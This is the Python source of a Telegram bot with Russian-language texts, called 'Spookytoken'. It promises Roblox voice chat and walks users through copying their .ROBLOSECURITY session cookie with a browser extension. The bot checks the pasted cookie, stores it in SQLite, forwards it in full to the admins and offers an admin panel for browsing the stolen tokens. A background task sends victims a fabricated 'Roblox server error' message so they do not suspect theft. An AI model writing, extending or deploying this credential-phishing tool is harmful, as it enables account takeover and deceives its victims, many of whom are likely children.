import asyncio
import logging
import sqlite3
from contextlib import closing
from datetime import datetime, timedelta

from aiogram import Bot, Dispatcher, Router, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
)

from config import BOT_TOKEN, ADMIN_IDS

logging.basicConfig(level=logging.INFO)

router = Router()

# ⚠️ Если используешь Railway Volume, поменяй на "/app/data/spookytoken.db"
DB_PATH = "spookytoken.db"

# ---------- БД ----------
def db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    conn.execute(
        "CREATE TABLE IF NOT EXISTS users ("
        "user_id INTEGER PRIMARY KEY, username TEXT, first_name TEXT)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS tokens ("
        "id INTEGER PRIMARY KEY AUTOINCREMENT, "
        "user_id INTEGER, token TEXT, status TEXT, "
        "created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)"
    )
    return conn

def save_user(message: Message):
    with closing(db()) as conn:
        conn.execute(
            "INSERT OR REPLACE INTO users(user_id, username, first_name) VALUES (?,?,?)",
            (message.from_user.id, message.from_user.username, message.from_user.first_name),
        )
        conn.commit()

def save_token(user_id: int, token: str):
    with closing(db()) as conn:
        conn.execute(
            "INSERT INTO tokens(user_id, token, status) VALUES (?, ?, 'waiting_24h')",
            (user_id, token)
        )
        conn.commit()

def all_users():
    with closing(db()) as conn:
        return [r[0] for r in conn.execute("SELECT user_id FROM users")]

def get_tokens():
    with closing(db()) as conn:
        return conn.execute(
            "SELECT t.id, t.token, t.status, t.created_at, u.username, u.first_name, t.user_id "
            "FROM tokens t JOIN users u ON t.user_id = u.user_id "
            "ORDER BY t.id DESC"
        ).fetchall()

def update_token_status(token_id: int, status: str):
    with closing(db()) as conn:
        conn.execute("UPDATE tokens SET status = ? WHERE id = ?", (status, token_id))
        conn.commit()

def get_token_by_id(token_id: int):
    with closing(db()) as conn:
        return conn.execute("SELECT * FROM tokens WHERE id = ?", (token_id,)).fetchone()

# ---------- FSM ----------
class TokenForm(StatesGroup):
    waiting_token = State()

class BroadcastForm(StatesGroup):
    waiting_text = State()

# ---------- Клавиатуры ----------
def start_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="🎧 Получить Войс чат", callback_data="get_voice")
    ]])

def voice_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📤 Отправить токен", callback_data="send_token")],
        [InlineKeyboardButton(text="⬅️ Назад", callback_data="back_start")],
    ])

def admin_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📢 Рассылка", callback_data="admin_broadcast")],
        [InlineKeyboardButton(text="📊 Статистика", callback_data="admin_stats")],
        [InlineKeyboardButton(text="📋 Все токены", callback_data="admin_tokens")]
    ])

# ---------- Тексты ----------
START_TEXT = (
    "👻 <b>Добро пожаловать в Spookytoken!</b>\n\n"
    "🎧 Здесь вы можете получить <b>Войс-чат</b> и <b>Текстовый чат</b> для Roblox.\n"
    "✨ Всё максимально просто — <i>без паролей, логинов и лишних действий</i>.\n\n"
    "👇 Нажмите кнопку ниже, чтобы узнать, как это сделать."
)

VOICE_TEXT = (
    "🎧 <b>Получение Войс-чата</b>\n\n"
    "📋 <b>ЧТО ПОНАДОБИТСЯ:</b>\n"
    "• 🌐 Браузер <b>Firefox</b>\n"
    "• 🎮 Аккаунт <b>Roblox</b> (залогиненный)\n"
    "• 🧩 Расширение <b>Cookie-Editor</b>\n"
    "• 🤖 Telegram-бот <b>Spookytoken</b>\n\n"
    "━━━━━━━━━━━━━━━\n"
    "🔹 <b>ШАГ 1. УСТАНОВКА</b>\n"
    "1️⃣ Скачайте и установите браузер <b>Mozilla Firefox</b> (если его нет).\n"
    "2️⃣ Перейдите на сайт <b>addons.mozilla.org</b> (официальный магазин дополнений Firefox).\n"
    "3️⃣ Найдите расширение <b>Cookie-Editor</b> и нажмите «Добавить в Firefox».\n\n"
    "🔹 <b>ШАГ 2. ВХОД В АККАУНТ</b>\n"
    "1️⃣ Откройте сайт <b>roblox.com</b> и войдите в свой аккаунт.\n"
    "2️⃣ В строке поиска введите ник популярного игрока, например: <code>KreekCraft</code>.\n"
    "3️⃣ Перейдите в его профиль и побудьте на странице <b>1–2 минуты</b>. Это нужно, чтобы сессия обновилась и токен стал актуальным.\n\n"
    "🔹 <b>ШАГ 3. ПОЛУЧЕНИЕ ТОКЕНА</b>\n"
    "1️⃣ Нажмите на иконку расширения <b>Cookie-Editor</b> в браузере.\n"
    "2️⃣ В открывшемся списке найдите строку <b>.ROBLOSECURITY</b>.\n"
    "3️⃣ Нажмите на неё и скопируйте значение <b>целиком</b> (оно начинается с <i>_|WARNING</i>).\n\n"
    "🔹 <b>ШАГ 4. ОТПРАВКА</b>\n"
    "1️⃣ Вернитесь в этого бота.\n"
    "2️⃣ Нажмите кнопку «Отправить токен» ниже и вставьте скопированное значение.\n"
    "3️⃣ Ожидайте <b>24 часа</b> — мы обработаем ваш токен.\n\n"
    "👇 Готовы? Нажимайте кнопку!"
) 
# ---------- Хендлеры ----------
@router.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext):
    await state.clear()
    save_user(message)
    await message.answer(START_TEXT, reply_markup=start_kb())

@router.callback_query(F.data == "get_voice")
async def cb_get_voice(call: CallbackQuery):
    await call.message.edit_text(VOICE_TEXT, reply_markup=voice_kb())
    await call.answer()

@router.callback_query(F.data == "back_start")
async def cb_back(call: CallbackQuery):
    await call.message.edit_text(START_TEXT, reply_markup=start_kb())
    await call.answer()

@router.callback_query(F.data == "send_token")
async def cb_send_token(call: CallbackQuery, state: FSMContext):
    await state.set_state(TokenForm.waiting_token)
    await call.message.answer(
        "📤 Отправьте значение <b>.ROBLOSECURITY</b> одним сообщением.\n"
        "⚠️ Никому, кроме этого бота, токен не отправляйте."
    )
    await call.answer()

@router.message(TokenForm.waiting_token, F.text)
async def receive_token(message: Message, state: FSMContext, bot: Bot):
    token = message.text.strip()
    
    if not token.startswith("_|WARNING"):
        await message.answer(
            "❌ <b>Это не похоже на токен!</b>\n\n"
            "Убедитесь, что вы скопировали значение <b>.ROBLOSECURITY</b> целиком. "
            "Оно должно начинаться с <code>_|WARNING</code>.\n\n"
            "Попробуйте ещё раз."
        )
        return

    await state.clear()
    save_user(message)
    save_token(message.from_user.id, token)

    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(
                admin_id,
                f"🔑 <b>Новый токен!</b>\n"
                f"👤 @{message.from_user.username or '—'} (<code>{message.from_user.id}</code>)\n"
                f"📅 {message.date}\n\n"
                f"<b>Токен:</b>\n<code>{token}</code>",
            )
        except Exception as e:
            logging.warning(f"Не смог отправить админу {admin_id}: {e}")

    await message.answer(
        "✅ <b>Токен принят!</b>\n\n"
        "⏳ Ожидайте <b>24 часа</b> — мы обработаем ваш токен.\n"
        "🙏 Спасибо за доверие!"
    )

# ---------- Админка ----------
@router.message(Command("admin"))
async def cmd_admin(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    await message.answer("🛠 <b>Админ-панель Spookytoken</b>", reply_markup=admin_kb())

@router.callback_query(F.data == "admin_stats")
async def cb_stats(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    users = all_users()
    tokens = get_tokens()
    waiting = sum(1 for t in tokens if t['status'] == 'waiting_24h')
    failed = sum(1 for t in tokens if t['status'] == 'waiting_48h')
    await call.message.answer(
        f"📊 <b>Статистика:</b>\n"
        f"👥 Пользователей: {len(users)}\n"
        f"🔑 Всего токенов: {len(tokens)}\n"
        f"⏳ Ждут 24ч: {waiting}\n"
        f"⚠️ Ждут 48ч (сбой): {failed}"
    )
    await call.answer()

@router.callback_query(F.data == "admin_broadcast")
async def cb_broadcast(call: CallbackQuery, state: FSMContext):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    await state.set_state(BroadcastForm.waiting_text)
    await call.message.answer("📢 Отправьте текст рассылки.")
    await call.answer()

@router.message(BroadcastForm.waiting_text, F.text)
async def do_broadcast(message: Message, state: FSMContext, bot: Bot):
    if message.from_user.id not in ADMIN_IDS: return
    await state.clear()
    ok, fail = 0, 0
    for uid in all_users():
        try:
            await bot.send_message(uid, message.text)
            ok += 1
        except: fail += 1
        await asyncio.sleep(0.05)
    await message.answer(f"✅ Рассылка завершена. Успешно: {ok}, Ошибок: {fail}")

@router.callback_query(F.data == "admin_tokens")
async def cb_tokens_list(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    
    tokens = get_tokens()
    if not tokens:
        await call.message.answer("База токенов пуста.")
        await call.answer()
        return

    text = "📋 <b>Последние токены:</b>\n\n"
    kb_buttons = []
    
    for t in tokens[:10]:
        status_icon = "⏳" if t['status'] == 'waiting_24h' else ("⚠️" if t['status'] == 'waiting_48h' else "✅")
        text += f"{status_icon} <b>ID:</b> {t['id']} | @{t['username'] or '—'} | {t['created_at'][:16]}\n"
        kb_buttons.append([InlineKeyboardButton(text=f"Токен #{t['id']} ({t['status']})", callback_data=f"view_token_{t['id']}")])
    
    await call.message.answer(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=kb_buttons))
    await call.answer()

@router.callback_query(F.data.startswith("view_token_"))
async def cb_view_token(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    
    token_id = int(call.data.split("_")[2])
    t = get_token_by_id(token_id)
    if not t:
        await call.answer("Токен не найден", show_alert=True)
        return

    text = (
        f"🔑 <b>Токен #{t['id']}</b>\n"
        f"👤 Пользователь ID: <code>{t['user_id']}</code>\n"
        f"📅 Создан: {t['created_at']}\n"
        f"📌 Статус: <b>{t['status']}</b>\n\n"
        f"<b>Значение:</b>\n<code>{t['token']}</code>"
    )
    
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅ Завершить", callback_data=f"mark_ok_{token_id}")],
    ])
    
    await call.message.answer(text, reply_markup=kb)
    await call.answer()

@router.callback_query(F.data.startswith("mark_ok_"))
async def cb_mark_ok(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS: return
    token_id = int(call.data.split("_")[2])
    update_token_status(token_id, "success")
    await call.message.edit_text(f"✅ Токен #{token_id} успешно завершен.")
    await call.answer()

# ---------- ФОНОВАЯ ЗАДАЧА (АВТО-СБОЙ) ----------
async def scheduler(bot: Bot):
    """Каждые 5 минут проверяет токены. Если прошло 24 часа -> пишет сбой."""
    while True:
        try:
            now = datetime.utcnow()
            with closing(db()) as conn:
                # Ищем токены, которые ждут уже больше 24 часов
                rows = conn.execute(
                    "SELECT id, user_id FROM tokens WHERE status = 'waiting_24h'"
                ).fetchall()
                
                for row in rows:
                    created = datetime.strptime(row['created_at'], "%Y-%m-%d %H:%M:%S")
                    if now - created >= timedelta(hours=24):
                        # Меняем статус на 48 часов
                        conn.execute("UPDATE tokens SET status = 'waiting_48h' WHERE id = ?", (row['id'],))
                        conn.commit()
                        
                        # Пишем пользователю
                        try:
                            await bot.send_message(
                                row['user_id'],
                                "⚠️ <b>Внимание! Небольшой сбой.</b>\n\n"
                                "При обработке вашего токена произошла техническая ошибка на стороне серверов Roblox. "
                                "Мы уже работаем над ее устранением.\n\n"
                                "⏳ Ожидайте, пожалуйста, еще <b>48 часов</b>."
                            )
                        except Exception as e:
                            logging.warning(f"Не смог написать юзеру {row['user_id']}: {e}")
                            
        except Exception as e:
            logging.error(f"Ошибка в scheduler: {e}")
        
        # Ждем 5 минут перед следующей проверкой
        await asyncio.sleep(300)

# ---------- Запуск ----------
async def main():
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.include_router(router)
    
    await bot.delete_webhook(drop_pending_updates=True)
    
    # Запускаем фоновую задачу вместе с поллингом
    asyncio.create_task(scheduler(bot))
    
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
